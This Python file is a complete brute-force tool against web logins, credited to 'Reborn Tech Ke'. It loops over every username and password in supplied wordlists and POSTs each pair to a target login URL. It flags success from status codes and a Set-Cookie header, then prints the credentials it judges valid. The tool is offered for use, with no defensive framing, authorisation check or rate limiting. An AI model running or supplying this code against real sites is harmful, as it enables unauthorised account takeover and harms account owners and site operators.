import requests
import argparse

def attempt_login(url, username, password):
    data = {
        "username": username,
        "password": password
    }

    try:
        response = requests.post(url, data=data, timeout=5)

        print(f"[*] Trying {username}:{password} → Status: {response.status_code}")

        # DEBUGGING: Print headers and limited body
        print("   ↳ Headers:", dict(response.headers))
        print("   ↳ Body Preview:", response.text[:100])

        # BASIC SUCCESS CHECKS
        if response.status_code in [200, 302, 301] and "Set-Cookie" in response.headers:
            print(f"[+] Possible success with: {username}:{password}")
            return True

        # Handle 204 manually (check for differences manually)
        if response.status_code == 204:
            print(f"[?] Got 204 for {username}:{password} - Manual analysis required.")

    except requests.exceptions.RequestException as e:
        print(f"[!] Request failed: {e}")
    return False

def load_list(path):
    try:
        with open(path, 'r', encoding='utf-8', errors='ignore') as f:
            return [line.strip() for line in f if line.strip()]
    except Exception as e:
        print(f"[!] Error loading file {path}: {e}")
        return []

def main():
    parser = argparse.ArgumentParser(description="Web Login Brute Force Tool - Reborn Tech Ke")
    parser.add_argument("--url", required=True, help="Target login URL (e.g. https://example.com/login)")
    parser.add_argument("--userlist", required=True, help="Path to username wordlist")
    parser.add_argument("--passlist", required=True, help="Path to password wordlist")
    args = parser.parse_args()

    url = args.url
    usernames = load_list(args.userlist)
    passwords = load_list(args.passlist)

    print(f"\n[*] Starting brute force on: {url}")
    print(f"[*] Usernames: {len(usernames)}, Passwords: {len(passwords)}\n")

    for username in usernames:
        for password in passwords:
            if attempt_login(url, username, password):
                print(f"[✓] Login success may have occurred at {username}:{password}")
                return  # Stop after success (or remove this if you want full scan)

    print("\n[-] Brute force completed. No valid credentials found (or not detectable via status).")

if __name__ == "__main__":
    main()

